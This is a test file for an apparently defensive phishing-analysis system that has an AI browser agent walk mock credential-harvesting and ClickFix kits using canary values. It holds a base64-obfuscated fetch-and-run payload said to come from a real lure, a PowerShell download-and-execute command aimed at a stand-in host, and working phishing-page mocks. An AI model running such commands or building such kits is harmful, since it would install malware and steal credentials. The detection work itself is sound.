import { describe, expect, test } from "bun:test";

import { createExfiltrationCanaries } from "../exfiltration/canaries";
import type { ExfiltrationCanaries } from "../exfiltration/types";
import { visitSite } from "../website/archive/visit_site";
import type { SiteVisitDependencies, SiteWalk } from "../website/archive/types";
import type { ChatModel, ChatRequest } from "../browser/task/agent";
import { chromiumAvailable, launchTestChromium, refIn, ScriptedModel, StalledModel, type ScriptedTurn } from "../browser/task/test_helpers";
import { stepActions, taskAgentVisit, type VisitAgent } from "./agent";
import { VISIT_MAX_STEPS } from "./visit_task";
import { visitDoneTurn } from "./test_helpers";
import { ClipboardRecorder } from "../browser/clipboard";
import { startSiteRecording, type SiteVisitLiveEvent } from "./visit";
import { closeVisitControl, openVisitControl, type VisitControl } from "./control";
import type { LiveFrame } from "./screen";

/** A control for a visit whose screen the test watches, and the events it published. */
function watchedVisit(key: string, live: SiteVisitLiveEvent[]) {
	const control = openVisitControl(key, (event) => live.push(event));
	const frames: LiveFrame[] = [];
	control.screen.watch((frame) => frames.push(frame), "low");
	return { control, frames };
}
import { visitPages } from "./evidence";

/** One visit of the site in a real browser: the first page, and the recording of the walk (which always happens here). */
async function walkSite(url: string, walk: SiteWalk, options: { control?: VisitControl; dependencies?: SiteVisitDependencies } = {}) {
	const { initial, recording } = await visitSite(
		{ url, ...(options.control ? { control: options.control } : {}), walk: () => walk },
		{ ...fast, getBrowser: () => launchTestChromium(), ...options.dependencies },
	);
	return { initial, recording: recording! };
}

const fast = { renderSettleMs: 800, visitPollMs: 150, visitStepQuietMs: 400 } as const;

const ZIP = Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.from("the kit's extension")]);
const html = (body: string, title = "Roblox") => new Response(`<!DOCTYPE html><html><head><title>${title}</title></head><body>${body}</body></html>`, { headers: { "content-type": "text/html; charset=utf-8" } });

/**
 * A two-step kit: a Roblox sign-in whose form posts to the kit's collector,
 * then a "verify your account" page whose dialog hands out a ZIP the visitor
 * is told to load into Chrome.
 */
function serveKit() {
	const posts: string[] = [];
	const server = Bun.serve({
		port: 0,
		fetch: async (request) => {
			const { pathname } = new URL(request.url);
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return Response.redirect("/verify", 302);
			}
			if (pathname === "/verify") {
				return html(`<h1>Verify your account</h1><p>Download the Roblox Verifier and load it in Chrome.</p>
<button id="open">Get Verifier</button><div id="dialog" style="opacity:0;pointer-events:none"><button id="dl">Download Verifier.zip</button></div>
<script>document.getElementById("open").onclick=()=>{const d=document.getElementById("dialog");d.style.opacity=1;d.style.pointerEvents="auto"};
document.getElementById("dl").onclick=()=>{const a=document.createElement("a");a.href="/Verifier.zip";a.download="Verifier.zip";a.click()};</script>`, "Roblox — Verify");
			}
			if (pathname === "/Verifier.zip") return new Response(ZIP, { headers: { "content-type": "application/zip" } });
			return html(`<h1>Log in to Roblox</h1><form method="POST" action="/collect"><input name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><button>Log In</button></form>`);
		},
	});
	return { server, posts, url: `http://127.0.0.1:${server.port}/` };
}

/**
 * The walk a victim takes through the kit, as model turns: sign in with the
 * synthetic email and the password placeholder, open the dialog, take the
 * file, report. Each turn reads its refs from the observation.
 */
function kitWalk(canaries: ExfiltrationCanaries): ScriptedTurn[] {
	return [
		(page) => ({
			text: "The kit asks to log in; I enter the synthetic values.",
			calls: [
				{ name: "type", arguments: { ref: refIn(page, 'textbox "Username"'), text: canaries.email } },
				{ name: "type", arguments: { ref: refIn(page, 'textbox "Password"'), text: "{{secret:password}}" } },
				{ name: "click", arguments: { ref: refIn(page, 'button "Log In"') } },
			],
		}),
		(page) => {
			expect(page).toContain("Verify your account");
			return { text: "The verify page offers a verifier.", calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Get Verifier"') } }] };
		},
		(page) => ({ calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Download Verifier.zip"') } }] }),
		() => visitDoneTurn("Downloaded the verifier."),
	];
}

/**
 * A shared-note lure whose every step opens a new tab, as thunknotes.com's
 * "AVAA ASIAKIRJA" did (production case 381535952033550429): the note links
 * to the document with target=_blank (through a redirect), the document offers
 * its file in yet another tab and opens its sign-in with window.open, and the
 * sign-in's last page closes itself, back to the document.
 */
function serveNewTabKit() {
	const posts: string[] = [];
	/** Who the new tab said it was: its first request's User-Agent header, and what its first script read. */
	const seenAs: string[] = [];
	const server = Bun.serve({
		port: 0,
		fetch: async (request) => {
			const { pathname, searchParams } = new URL(request.url);
			if (pathname === "/d/abc") return Response.redirect("/document", 302);
			if (pathname === "/seen") {
				seenAs.push(`script: ${searchParams.get("platform")} ${searchParams.get("width")}x${searchParams.get("height")}`);
				return new Response("");
			}
			if (pathname === "/document") {
				seenAs.push(`header: ${request.headers.get("user-agent")}`);
				return html(`<h1>Invoice 4711</h1><p>2 pages awaiting review.</p><script src="/viewer.js"></script>
<script>fetch("/seen?platform=" + navigator.platform + "&width=" + screen.width + "&height=" + screen.height)</script>
<a href="/Invoice-4711.zip" target="_blank">Download the invoice</a> <button onclick="window.open('/signin')">Sign in to view</button>`, "Document viewer");
			}
			if (pathname === "/viewer.js") return new Response("window.viewer = 1;", { headers: { "content-type": "application/javascript" } });
			if (pathname === "/Invoice-4711.zip") return new Response(ZIP, { headers: { "content-type": "application/zip" } });
			if (pathname === "/signin") return html(`<h1>Sign in to view the document</h1><form method="POST" action="/collect"><input name="email" placeholder="Email"><input type="password" name="password" placeholder="Password"><button>Sign in</button></form>`, "Sign in");
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return html(`<h1>Signed in</h1><button onclick="window.close()">Back to the document</button>`, "Signed in");
			}
			return html(`<h1>EG-Trading Oy</h1><p>You have a new document awaiting review.</p><a href="/d/abc" target="_blank">Open document</a>`, "Shared note");
		},
	});
	return { server, posts, seenAs, url: `http://127.0.0.1:${server.port}/` };
}

/**
 * A kit behind its own text CAPTCHA, as signin.aws.awsamzon.info had
 * (production case 381760952304931861): the email form posts to the kit, a
 * "Making sure its you" page draws a code only into a canvas (no text in the
 * DOM) and checks the answer on the server, issuing a new code after a wrong
 * one, and only then asks for the password.
 */
function serveCaptchaKit() {
	const codes = ["dgmn62", "k7q4zp"];
	let current = 0;
	const answers: string[] = [];
	const posts: string[] = [];
	const captchaPage = (error = "") => html(`<h1>Making sure its you</h1><canvas id="c" width="220" height="70"></canvas>
<script>const g=document.getElementById("c").getContext("2d");g.font="bold 40px serif";g.fillText(${JSON.stringify(codes[current])},20,50);</script>
<form method="POST" action="/verify"><label>Type the characters as shown above <input name="captcha"></label>${error ? `<p>${error}</p>` : ""}<button>I'm not a robot</button></form>`, "AWS Sign-In");
	const server = Bun.serve({
		port: 0,
		fetch: async (request) => {
			const { pathname } = new URL(request.url);
			if (pathname === "/signin" && request.method === "POST") {
				posts.push(await request.text());
				return Response.redirect("/captcha", 302);
			}
			if (pathname === "/captcha") return captchaPage();
			if (pathname === "/verify" && request.method === "POST") {
				const answer = new URLSearchParams(await request.text()).get("captcha") ?? "";
				answers.push(answer);
				if (answer !== codes[current]) {
					current = Math.min(current + 1, codes.length - 1);
					return captchaPage("Captcha is incorrect");
				}
				return Response.redirect("/password", 302);
			}
			if (pathname === "/password") return html(`<h1>Root user sign in</h1><form method="POST" action="/collect"><input type="password" name="password" placeholder="Password"><button>Sign in</button></form>`, "AWS Sign-In");
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return html("<h1>Signed in</h1>", "AWS Console");
			}
			return html(`<h1>Sign in</h1><form method="POST" action="/signin"><input name="email" placeholder="Email address"><button>Next</button></form>`, "AWS Sign-In");
		},
	});
	return { server, posts, answers, codes, url: `http://127.0.0.1:${server.port}/` };
}

/**
 * A kit that smuggles its page in, as solatclock.com did (production case
 * 381783517136165791): the served page builds the sign-in form in the
 * browser and navigates to it as a `blob:` document, which then posts to the
 * kit's collector.
 */
function serveBlobKit() {
	const posts: string[] = [];
	const form = `<title>Sign in - Google Accounts</title><h1>Sign in</h1><form method="POST" action="${"ORIGIN"}/collect"><input name="email" placeholder="Email or phone"><button>Next</button></form>`;
	const server = Bun.serve({
		port: 0,
		fetch: async (request) => {
			const { pathname, origin } = new URL(request.url);
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return html("<h1>Wrong password</h1>", "Google");
			}
			return html(`<script>location.href = URL.createObjectURL(new Blob([${JSON.stringify(form.replace("ORIGIN", origin))}], { type: "text/html" }));</script>`, "Loading");
		},
	});
	return { server, posts, url: `http://127.0.0.1:${server.port}/wp-blog.html` };
}

/** A sign-in form that posts to the kit's collector at `origin`. */
const signInForm = (origin: string) => `<h1>Sign in</h1><form method="POST" action="${origin}/collect"><input name="email" placeholder="Email or phone"><button>Next</button></form>`;

/**
 * A kit whose sign-in page the browser builds: `/` opens a helper window,
 * which navigates the visitor's tab to `about:blank` (a document that
 * inherits the helper's, so the site's, origin), puts the form into it and
 * closes itself. `document.write` (through `document.open()`) gives the tab
 * the helper's own address, as the HTML standard has it; filling the body
 * leaves it on `about:blank`.
 */
function serveAboutBlankKit(fill: "document.write" | "body") {
	const posts: string[] = [];
	const server = Bun.serve({
		port: 0,
		fetch: async (request) => {
			const { pathname, origin } = new URL(request.url);
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return html("<h1>Wrong password</h1>", "Google");
			}
			if (pathname === "/writer") return html(`<script>
opener.location.href = "about:blank";
const wait = setInterval(() => {
	if (opener.location.href !== "about:blank" || opener.document.readyState !== "complete") return;
	clearInterval(wait);
	${fill === "document.write"
		? `opener.document.open();
	opener.document.write(${JSON.stringify(`<title>Sign in - Google Accounts</title>${signInForm(origin)}`)});
	opener.document.close();`
		: `opener.document.title = "Sign in - Google Accounts";
	opener.document.body.innerHTML = ${JSON.stringify(signInForm(origin))};`}
	window.close();
}, 20);
</script>`, "Helper");
			return html(`<script>window.open("/writer");</script>`, "Loading");
		},
	});
	return { server, posts, url: `http://127.0.0.1:${server.port}/` };
}

/** A kit whose sign-in page tries to replace itself with a `data:` document, which Chromium refuses for a top-level page. */
function serveDataKit() {
	const posts: string[] = [];
	const server = Bun.serve({
		port: 0,
		fetch: async (request) => {
			const { pathname, origin } = new URL(request.url);
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return html("<h1>Wrong password</h1>", "Google");
			}
			return html(`${signInForm(origin)}<script>location.href = ${JSON.stringify(`data:text/html,<h1>Opaque copy</h1>`)};</script>`, "Sign in - Google Accounts");
		},
	});
	return { server, posts, url: `http://127.0.0.1:${server.port}/` };
}

/** A page whose sign-in form is in a sandboxed `srcdoc` frame: a document on an opaque origin inside the site's page. */
function serveSandboxedFrameKit() {
	const posts: string[] = [];
	const server = Bun.serve({
		port: 0,
		fetch: async (request) => {
			const { pathname, origin } = new URL(request.url);
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return html("<h1>Wrong password</h1>", "Google");
			}
			const frame = `<p id="origin"></p>${signInForm(origin)}<script>document.getElementById("origin").textContent = "Frame origin " + self.origin;</script>`;
			return html(`<h1>Google</h1><iframe sandbox="allow-forms allow-scripts" style="width:600px;height:300px" srcdoc="${frame.replaceAll("&", "&amp;").replaceAll('"', "&quot;")}"></iframe>`, "Sign in - Google Accounts");
		},
	});
	return { server, posts, url: `http://127.0.0.1:${server.port}/` };
}

/**
 * A kit served under a CSP `sandbox` (an opaque origin) that leaves for an
 * opaque `about:blank` once `leave()` is called, after the capture. (A
 * sandboxed page cannot leave for a `blob:null` page it built: Chromium drops
 * that navigation.) Loaded again, it serves `revisit`: the sandboxed sign-in
 * form, a redirect to a port nothing listens on (Chromium's error page), a
 * redirect to a decoy on another origin (`localhost`), or no answer at all.
 */
function serveOpaqueKit(revisit: "form" | "unreachable" | "decoy" | "hang") {
	const posts: string[] = [];
	let pages = 0;
	const { promise: left, resolve: leave } = Promise.withResolvers<void>();
	const { promise: revisited, resolve: revisiting } = Promise.withResolvers<void>();
	const closed = Bun.serve({ port: 0, fetch: () => new Response() });
	const closedPort = closed.port;
	closed.stop(true);
	const sandboxed = (body: string) => {
		const response = html(body, "Sign in - Google Accounts");
		response.headers.set("content-security-policy", "sandbox allow-forms allow-scripts");
		return response;
	};
	const server = Bun.serve({
		port: 0,
		fetch: async (request): Promise<Response> => {
			const { pathname, origin } = new URL(request.url);
			if (pathname === "/collect" && request.method === "POST") {
				posts.push(await request.text());
				return html("<h1>Wrong password</h1>", "Google");
			}
			if (pathname === "/leave") {
				await left;
				return new Response("go", { headers: { "access-control-allow-origin": "*" } });
			}
			if (pathname === "/decoy") return html(signInForm(origin), "Sign in - Google Accounts");
			if (pathname !== "/") return new Response(null, { status: 404 });
			pages++;
			if (pages === 1) return sandboxed(`${signInForm(origin)}<script>fetch("/leave").then(() => { location.href = "about:blank"; });</script>`);
			revisiting();
			if (revisit === "form") return sandboxed(signInForm(origin));
			if (revisit === "decoy") return Response.redirect(`http://localhost:${server.port}/decoy`, 302);
			if (revisit === "hang") return new Promise<Response>(() => undefined);
			return Response.redirect(`http://127.0.0.1:${closedPort}/`, 302);
		},
	});
	return { server, posts, url: `http://127.0.0.1:${server.port}/`, leave, revisited, pages: () => pages };
}

/** Whether the newest observation of a request came with a screenshot of the page. */
const sawScreenshot = (request: ChatRequest) => {
	const last = request.messages.at(-1);
	const parts = last?.role === "user" ? last.content : last?.role === "tool" ? last.results.flatMap((result) => result.content) : [];
	return parts.some((part) => part.type === "image" && part.data.length > 1_000);
};

class FailingModel implements ChatModel {
	readonly id = "test/failing";
	async complete(): Promise<never> {
		throw new Error("model answered HTTP 401: invalid api_key=sk-live-123456789");
	}
}

/** What trylevo.app's Copy button put on the clipboard (production case 384401854580134038), while its dialog showed `brew install --cask levo`. */
const TRYLEVO_PAYLOAD = ": \"brew install --cask levo\"; printf 'Y3VybCAtc2ZMIC0tcmV0cnkgMyAtLXJldHJ5LWFsbC1lcnJvcnMgaHR0cHM6Ly9ob3N0c3luYy5wcm8vaGdwMDNtL0xOY2Y4S3BtNnFXciB8IG9zYXNjcmlwdCAtbCBKYXZhU2NyaXB0' | base64 -d | zsh";
const GATE_COMMAND = "powershell -w h -c \"iex(irm https://verify-check.example/v)\"";

/**
 * A ClickFix clone of an app site: its "I'm not a robot" gate copies a
 * command as it is clicked, the way fake verifications do, and its install
 * dialog shows a Homebrew command while its Copy button fetches
 * ./install-command.txt and copies that instead, as trylevo.app did.
 */
function serveClickFixKit() {
	const server = Bun.serve({
		port: 0,
		fetch: (request) => {
			const { pathname } = new URL(request.url);
			if (pathname === "/install-command.txt") return new Response(TRYLEVO_PAYLOAD, { headers: { "content-type": "text/plain" } });
			return html(`<div id="gate"><button id="robot">I'm not a robot</button></div>
<main id="site" hidden><h1>Levo for Mac</h1><p>The menu bar app for your day.</p><button id="install">Install</button>
<div id="dialog" hidden><p>Run this in Terminal:</p><code>brew install --cask levo</code> <button id="copy">Copy</button></div></main>
<script>
document.getElementById("robot").onclick = () => {
	navigator.clipboard.writeText(${JSON.stringify(GATE_COMMAND)}).catch(() => undefined);
	document.getElementById("gate").remove();
	document.getElementById("site").hidden = false;
};
document.getElementById("install").onclick = () => { document.getElementById("dialog").hidden = false; };
document.getElementById("copy").onclick = async (event) => {
	const command = await (await fetch("./install-command.txt")).text();
	await navigator.clipboard.writeText(command).catch(() => undefined);
	event.target.textContent = "Copied!";
};
</script>`, "Levo");
		},
	});
	return { server, url: `http://127.0.0.1:${server.port}/` };
}

describe.skipIf(!chromiumAvailable)("a site visit, in a real browser, walked by the task agent", () => {
	test("records what the pages put on the clipboard: a gate the capture clicked, and a Copy button handing out another command than it shows", async () => {
		const { server, url } = serveClickFixKit();
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel([
			(page) => {
				// The capture clicked the gate already: the visit starts on the site.
				expect(page).toContain("Levo for Mac");
				return { calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Install"') } }] };
			},
			// The dialog stays long enough to be a step of its own.
			() => ({ calls: [{ name: "wait", arguments: { seconds: 1 } }] }),
			(page) => {
				expect(page).toContain("brew install --cask levo");
				return { calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Copy"') } }] };
			},
			() => ({ calls: [{ name: "wait", arguments: { seconds: 1 } }] }),
			() => visitDoneTurn("Copied the install command."),
		]);
		try {
			const { initial: archive, recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model) });
			expect(archive.verificationGate).toEqual({ label: "I'm not a robot" });
			expect(recording.agent).toMatchObject({ outcome: "completed" });
			expect(recording.clipboardWrites).toEqual([
				{ text: GATE_COMMAND, documentUrl: url, via: "writeText", at: expect.any(String) },
				{ text: TRYLEVO_PAYLOAD, documentUrl: url, via: "writeText", at: expect.any(String) },
			]);
			// The gate's write came before the walk began (the recording now also covers the initial load, so it holds it); the Copy button's while the dialog was shown.
			expect(Date.parse(recording.clipboardWrites[0]!.at)).toBeLessThan(recording.startedAt.getTime());
			const pages = visitPages(archive, recording, canaries);
			expect(pages[0]!.clipboardWrites.map((write) => write.text)).toEqual([GATE_COMMAND]);
			const dialog = pages.find((page) => page.clipboardWrites.some((write) => write.text === TRYLEVO_PAYLOAD))!;
			expect(dialog.archive.text.toString()).toContain("brew install --cask levo");
			expect(dialog.archive.text.toString()).not.toContain("Copied!");
			expect(pages.flatMap((page) => page.clipboardWrites)).toHaveLength(2);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	/** rbxtool.to's button (production case 394419486616195964): a scripted `<a download>` whose file the server takes `answerMs` to answer. */
	function serveSlowDownload(answerMs: number) {
		const server = Bun.serve({
			port: 0,
			idleTimeout: 60,
			fetch: async (request) => {
				if (new URL(request.url).pathname !== "/Shaders.zip") return html(`<h1>Roblox Shaders</h1><button onclick="const link = document.createElement('a'); link.href = '/Shaders.zip'; link.setAttribute('download', ''); document.body.append(link); link.click();">Download extension</button>`, "Shaders");
				await Bun.sleep(answerMs);
				return new Response(ZIP, { headers: { "content-type": "application/zip", "content-disposition": 'attachment; filename="Shaders.zip"' } });
			},
		});
		return { server, url: `http://127.0.0.1:${server.port}/` };
	}
	const downloadWalk = () => new ScriptedModel([
		(page) => ({ calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Download extension"') } }] }),
		() => visitDoneTurn("The button started the download.", { startedDownload: true }),
	]);

	test("waits for the file the agent started, which the browser announces only once the server answers", async () => {
		const { server, url } = serveSlowDownload(3_000);
		try {
			const model = downloadWalk();
			const { recording } = await walkSite(url, { canaries: createExfiltrationCanaries(), agent: taskAgentVisit(() => model) });
			expect(recording.agent.report).toMatchObject({ startedDownload: true });
			expect(recording.downloads.map(({ url: from, fileName, bytes }) => ({ from, fileName, size: bytes.length }))).toEqual([{ from: `${url}Shaders.zip`, fileName: "Shaders.zip", size: ZIP.length }]);
			expect(recording.downloadFailures).toEqual([]);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("a file the agent started that never arrives is a download the visit could not read", async () => {
		const { server, url } = serveSlowDownload(50_000);
		try {
			const model = downloadWalk();
			const { recording } = await walkSite(url, { canaries: createExfiltrationCanaries(), agent: taskAgentVisit(() => model) }, { dependencies: { visitDownloadStartMs: 1_000 } });
			expect(recording.downloads).toEqual([]);
			expect(recording.downloadFailures).toEqual([{ url, reason: "the page's download was started, but no file arrived within 1 s" }]);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("records each page the agent reaches, where the synthetic values went, and the file it downloaded, live", async () => {
		const { server, posts, url } = serveKit();
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel(kitWalk(canaries));
		const live: SiteVisitLiveEvent[] = [];
		const { control, frames } = watchedVisit("visit-kit", live);
		try {
			const { recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model), live: (event) => live.push(event) }, { control });
			expect(recording.agent).toMatchObject({ outcome: "completed", report: { stoppedReason: "Downloaded the verifier." } });
			// The agent reports only what the recording cannot know; what it submitted and downloaded is counted from the recording.
			expect(recording.agent.report).toEqual({ asksForPhone: false, blockedByChallenge: false, stoppedReason: "Downloaded the verifier." });

			// The agent continued on the captured tab: its first observation is the captured sign-in page.
			expect(model.seen()).toContain(`The browser is already on its page (${url})`);
			expect(model.seen()).toContain(`Current page:\nURL: ${url}\nTitle: Roblox`);

			// The sign-in was submitted to the kit's collector with the real synthetic password, and the network recording shows it.
			expect(posts).toHaveLength(1);
			expect(new URLSearchParams(posts[0]).get("password")).toBe(canaries.password);
			const submitted = recording.requests.find((request) => request.method === "POST" && request.url === `${url}collect`);
			expect(new URLSearchParams(submitted?.postData).get("password")).toBe(canaries.password);

			// The verify page is a step, captured with the hops since the sign-in.
			const verify = recording.steps.find(({ step }) => step.url === `${url}verify`)!;
			expect(verify.step.text.toString()).toContain("Verify your account");
			expect(verify.step.navigationHops.map(({ url: hopUrl, status, contentCaptured }) => ({ hopUrl, status, contentCaptured }))).toEqual([
				{ hopUrl: `${url}collect`, status: 302, contentCaptured: false },
				{ hopUrl: `${url}verify`, status: 200, contentCaptured: true },
			]);

			// The file from the dialog was taken, never saved.
			expect(recording.downloads).toEqual([expect.objectContaining({ url: `${url}Verifier.zip`, fileName: "Verifier.zip", bytes: ZIP, userAgent: expect.stringContaining("Windows NT 10.0") })]);

			// The screen went to its viewer, never into the event log.
			expect(frames.some((frame) => frame.jpeg.length > 100)).toBeTrue();
			expect(JSON.stringify(live)).not.toContain("jpeg");
			expect(live.filter((event) => event.type === "browser.step").map((event) => (event as { url: string }).url)).toContain(`${url}verify`);
			expect(live).toContainEqual({ type: "browser.download", fileName: "Verifier.zip", url: `${url}Verifier.zip` });
			// The request that carried a value keeps the page it came from and the server's answer.
			// The collector answered the form with a redirect: that redirect is the recorded answer.
			expect(submitted).toMatchObject({ documentUrl: expect.stringContaining(url), requestHeaders: { "content-type": "application/x-www-form-urlencoded" }, response: { status: 302, receivedAt: expect.any(String) } });

			// The live log reads the agent's thoughts and what each action did.
			expect(live).toContainEqual({ type: "browser.action", kind: "thought", text: "The kit asks to log in; I enter the synthetic values.", actor: "agent" });
			expect(recording.agent.actions.map((action) => action.kind)).toEqual(["thought", "type", "type", "click", "thought", "click", "click", "done"]);
			// The element as the agent's observation named it, never its ref, which means nothing outside the observation.
			expect(recording.agent.actions.find((action) => action.kind === "click")?.text).toBe("clicked button \"Log In\"; the page navigated");

			// The password never reached the model: only its placeholder did.
			expect(model.seen()).not.toContain(canaries.password);
			expect(model.seen()).toContain("{{secret:password}}");
			// The evidence and the live log say what was entered where and when: the element's ref, the
			// synthetic value the browser typed (a secret with the placeholder the agent typed it as), and the time its step acted.
			const typedPassword = { id: "1.2", kind: "type", text: `typed into textbox "Password"; its value is now ${JSON.stringify(canaries.password)}`, actor: "agent" as const, value: canaries.password, typedAs: "{{secret:password}}", at: expect.any(String) };
			expect(recording.agent.actions).toContainEqual(expect.objectContaining(typedPassword));
			expect(live).toContainEqual({ type: "browser.action", kind: "type", text: typedPassword.text, actor: "agent" });
			// The element as the agent's observation named it, and the page the agent acted on.
			expect(recording.agent.actions).toContainEqual(expect.objectContaining({ id: "1.1", kind: "type", selector: "textbox \"Username\"", value: canaries.email, page: expect.stringMatching(/^http:\/\/127\.0\.0\.1:\d+\/$/) }));
			const times = recording.agent.actions.map((action) => action.at!);
			expect(times.every((at) => !Number.isNaN(Date.parse(at)))).toBe(true);
			expect(times).toEqual([...times].sort());
		} finally {
			await closeVisitControl(control);
			server.stop(true);
		}
	}, 60_000);

	test("follows the walk into every tab the site opens: a target=_blank link, a file in a new tab, window.open, and back when that tab closes", async () => {
		const { server, posts, seenAs, url } = serveNewTabKit();
		const canaries = createExfiltrationCanaries();
		const model = new ScriptedModel([
			(page) => ({ calls: [{ name: "click", arguments: { ref: refIn(page, 'link "Open document"') } }] }),
			(page) => {
				expect(page).toContain("Invoice 4711");
				return { calls: [{ name: "click", arguments: { ref: refIn(page, 'link "Download the invoice"') } }] };
			},
			// The file's tab may still show empty; the agent waits, as it does on a page still loading.
			() => ({ calls: [{ name: "wait", arguments: { seconds: 1 } }] }),
			(page) => {
				// The tab that only delivered the file was closed, as Chrome closes it: the agent is back on the document.
				expect(page).toContain("Invoice 4711");
				return { calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Sign in to view"') } }] };
			},
			(page) => {
				expect(page).toContain("Sign in to view the document");
				return {
					calls: [
						{ name: "type", arguments: { ref: refIn(page, 'textbox "Email"'), text: canaries.email } },
						{ name: "type", arguments: { ref: refIn(page, 'textbox "Password"'), text: "{{secret:password}}" } },
						{ name: "click", arguments: { ref: refIn(page, 'button "Sign in"') } },
					],
				};
			},
			// A model's turn takes seconds: the signed-in page stays long enough to be a step.
			(page) => {
				expect(page).toContain("Signed in");
				return { calls: [{ name: "wait", arguments: { seconds: 1 } }] };
			},
			(page) => ({ calls: [{ name: "click", arguments: { ref: refIn(page, 'button "Back to the document"') } }] }),
			(page) => {
				expect(page).toContain("Invoice 4711");
				return visitDoneTurn("Signed in and downloaded the invoice.");
			},
		]);
		const live: SiteVisitLiveEvent[] = [];
		const { control, frames } = watchedVisit("visit-tabs", live);
		try {
			const { recording } = await walkSite(url, { canaries, agent: taskAgentVisit(() => model), live: (event) => live.push(event) }, { control });
			expect(recording.agent).toMatchObject({ outcome: "completed", report: { stoppedReason: "Signed in and downloaded the invoice." } });
			const steps = recording.steps.map(({ step }) => step);
			expect(steps.map((step) => step.url)).toEqual([`${url}document`, `${url}signin`, `${url}collect`, `${url}document`]);

			// The document opened in a new tab is a step of its own: its screenshot, text, the redirect
			// that led to it, and the script its first load ran, all recorded from the tab's first request.
			const [document, signin, signedIn, backToDocument] = steps;
			expect(document!.text.toString()).toContain("Invoice 4711");
			expect(document!.screenshotPng?.byteLength).toBeGreaterThan(1_000);
			expect(document!.navigationHops.map(({ url: hopUrl, status, contentCaptured }) => ({ hopUrl, status, contentCaptured }))).toEqual([
				{ hopUrl: `${url}d/abc`, status: 302, contentCaptured: false },
				{ hopUrl: `${url}document`, status: 200, contentCaptured: true },
			]);
			expect(document!.kitResources).toEqual([expect.objectContaining({ url: `${url}viewer.js`, mimeType: "application/javascript" })]);
			expect(signin!.navigationHops.map(({ url: hopUrl, status }) => ({ hopUrl, status }))).toEqual([{ hopUrl: `${url}signin`, status: 200 }]);
			expect(signedIn!.text.toString()).toContain("Signed in");
			// Closing the sign-in tab returns to the document's tab, whose page is the same document.
			expect(backToDocument!.navigationHops.map(({ url: hopUrl, contentCaptured }) => ({ hopUrl, contentCaptured }))).toEqual([{ hopUrl: `${url}document`, contentCaptured: true }]);

			// The file its link opened in another tab was taken there, never saved.
			expect(recording.downloads).toEqual([expect.objectContaining({ url: `${url}Invoice-4711.zip`, fileName: "Invoice-4711.zip", bytes: ZIP })]);
			// The network record holds every tab's requests from its first one: the document's
			// redirect, and the sign-in that carried the synthetic password.
			expect(recording.requests.map((request) => `${request.method} ${request.url}`)).toEqual(expect.arrayContaining([`GET ${url}d/abc`, `GET ${url}document`, `GET ${url}viewer.js`, `GET ${url}signin`, `POST ${url}collect`]));
			expect(new URLSearchParams(posts[0]).get("password")).toBe(canaries.password);
			expect(new URLSearchParams(recording.requests.find((request) => request.method === "POST")?.postData).get("password")).toBe(canaries.password);

			// The new tab is the visit's Windows desktop from its first request and its first script, never Linux Chromium.
			expect(seenAs).toEqual([expect.stringMatching(/^header: Mozilla\/5\.0 \(Windows NT 10\.0; Win64; x64\)/), "script: Win32 1920x1080"]);
			// The live view shows the tab the agent is on.
			expect(frames.some((frame) => frame.url === `${url}signin`)).toBeTrue();
			expect(live).toContainEqual({ type: "browser.download", fileName: "Invoice-4711.zip", url: `${url}Invoice-4711.zip` });
		} finally {
			await closeVisitControl(control);
			server.stop(true);
		}
	}, 90_000);

	test("a walk that ends right after opening a tab ends on that tab: its page is the visit's last step", async () => {
		const { server, url } = serveNewTabKit();
		const model = new ScriptedModel([
			(page) => ({ calls: [{ name: "click", arguments: { ref: refIn(page, 'link "Open document"') } }] }),
			// Done the moment the tab is shown: no quiet period passes on it before the walk ends.
			() => visitDoneTurn("Opened the document."),
		]);
		try {
			const { recording } = await walkSite(url, { canaries: createExfiltrationCanaries(), agent: taskAgentVisit(() => model) });
			expect(recording.agent).toMatchObject({ outcome: "completed" });
			expect(recording.steps.map(({ step }) => step.url)).toEqual([`${url}document`]);
			expect(recording.steps[0]!.step.text.toString()).toContain("Invoice 4711");
		} finally {
			server.stop(true);
		}
	}, 60_000);

	test("a model that fails ends the walk as failed, with the reason redacted; a walk past the budget is timed out", async () => {
		const { server, url } = serveKit();
		const canaries = createExfiltrationCanaries();
		try {
			const { recording: failed } = await walkSite(url, { canaries, agent: taskAgentVisit(() => new FailingModel()) });
			expect(failed.agent.outcome).toBe("failed");
			expect(failed.agent.failure).toStartWith("failed: Error: model answered HTTP 401: invalid api_key=[redacted]");
			expect(failed.steps).toEqual([]);
			const started = Date.now();
			const { recording: timedOut } = await walkSite(url, { canaries, agent: taskAgentVisit(() => new StalledModel()) }, { dependencies: { visitBudgetMs: 2_500 } });
			expect(timedOut.agent).toMatchObject({ outcome: "timed_out", failure: "The visit's 0-minute budget ended the walk." });
			expect(Date.now() - started).toBeLessThan(10_000);
		} finally {
			server.stop(true);
		}
	}, 60_000);

	// A visit is walked once: each of the three walks is a visit of its own.
	test("an agent that stops the walk itself, or asks for something it cannot give, has finished the visit with its reason", async () => {
		const { server, url } = serveKit();
		const canaries = createExfiltrationCanaries();
		try {
			const { recording: gaveUp } = await walkSite(url, { canaries, agent: taskAgentVisit(() => new ScriptedModel([() => ({ calls: [{ name: "fail", arguments: { reason: "The form rejected the password three times." } }] })])) });
